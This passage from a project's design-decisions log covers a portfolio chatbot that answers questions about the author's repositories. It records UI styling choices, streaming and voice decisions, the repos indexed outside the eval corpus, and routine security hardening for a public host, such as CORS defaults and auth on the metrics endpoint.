- **Choice:** The chat UI is TypeScript with pages, components, hooks and one API client module. Streaming is a `fetch` with a ReadableStream SSE parser.
- **Rejected:** `EventSource` (GET only, cannot send the chat body).

## Chat UI: answers with receipts

- **Choice:** The answer is serif prose (Source Serif 4) with no bubble, the question is a small box on the right, and under each answer is a list of the files it came from with repo, path, lines and the commit hash. Geist and Geist Mono for the rest, one ink blue accent (#2B4ACB), 1px borders, two radii. All colours and sizes are tokens in `index.css`, with a dark set that follows the system. Motion only in four places: the pulsing dot while waiting for the first word, the streaming caret, the source rows arriving, and the side sheets.
- **Rejected:** The earlier neo-brutalist theme (yellow, orange, black offset shadows). It made every element loud, so the answer was no louder than a badge, and it looked like a UI kit rather than something made for this app. Avatars, bouncing dots and a theme toggle were also cut.
- **Why:** A recruiter reads the answer; an engineer checks the files. The source list is the part that proves the answer, so it is the one designed moment and everything around it is quiet. Geist and the blue accent are shared with my gateway dashboard and the Sasta playground, so the three projects look related.

## Chat UI: small calls

- **The "cut off" notice** comes from `truncated` on the `done` event, read in one function, `isTooLongAnswer` in `chat-ui/src/lib/chatMessage.ts`, with a test.
- **Voice:** no call button in the browser. A web call would need the Vapi SDK, a public key in the bundle and a microphone prompt, which is one more way for a demo to fail. If `/v1/status` has `features.voice_number`, the chat shows the number as a phone link and calls it experimental; otherwise nothing.
- **No header portal.** "New chat" sits under the composer. The "What I can do" side panel sits on the right on wide screens, and on narrower screens a "Guide" button in `Header.tsx` opens it as a sheet through `PanelContext` in `Layout.tsx` instead of a portal.
- **Readiness is polled twice** (header dot and the composer's "waking up" line each call `/ready`, once a minute when up). Sharing it would need a context for one boolean; two cheap polls were simpler.
- **The trace drawer and the mobile panel are one `Sheet` dialog**: focus moves in, Tab stays inside, Escape closes, and focus goes back to the opener.

## The live index has repos the eval corpus does not

- **Choice:** The live collection indexes seven repos that are not in the pinned `eval/corpus.yaml`: kyrosaga, Typeahead-System, Khaao, razor_pay-hackathon, CSES-BOOKMARKER, llm-gateway and sasta-ollama. They are listed in `repos.yaml`.
- **Why:** I want recruiters to get answers about these from their READMEs, not only from a one-line GitHub description. I did not add them to the corpus because the eval numbers are only comparable while the corpus stays the same.

## A public host

- **CORS is off by default.** The built UI is served by the same app and the dev UI goes through the Vite proxy, so no other site needs to call the API from a browser. `ALLOWED_ORIGINS` lists any that should. Before, every origin was allowed, so any page could make its visitors' browsers spend my model budget.
- **`/metrics` needs `ADMIN_KEY` or `METRICS_TOKEN` and is off without either.** Before, it was public when `ADMIN_KEY` was empty.
- **The public index status has no error text.** A failed job's error can hold hostnames and URLs, so it stays on `/admin/jobs`; the public page only says `failed`.
- **Voice checks the secret before reading the body,** so a caller without it cannot make the server parse anything.
- **A GitHub file read stops at the size cap as the bytes arrive,** not by the length header, which a chunked or compressed response does not give truthfully.
- **Booking is on only when `CAL_API_KEY` is set and `CAL_EVENT_TYPE_ID` is a number,** everywhere it is checked (prompt, tools, status page, `/ready`); before, the key alone turned it on and every booking then failed.
- **Spoken answers lose markdown as they stream:** a link becomes its label and `**`, `__`, `#` and list markers are dropped even when a token cuts them in half, and the voice prompt asks for no links.

## Cut on purpose

- Conversations and messages tables, thumbs up and down: nobody logs in, and keeping visitor text is a privacy cost with no use yet.
- A non-streaming chat endpoint: the web UI only uses the stream, and voice has its own route.
- An `eval_runs` table: the status page reads the committed eval result file.
- An `/about` page.
- A Postgres or Redis rate limiter (see above).
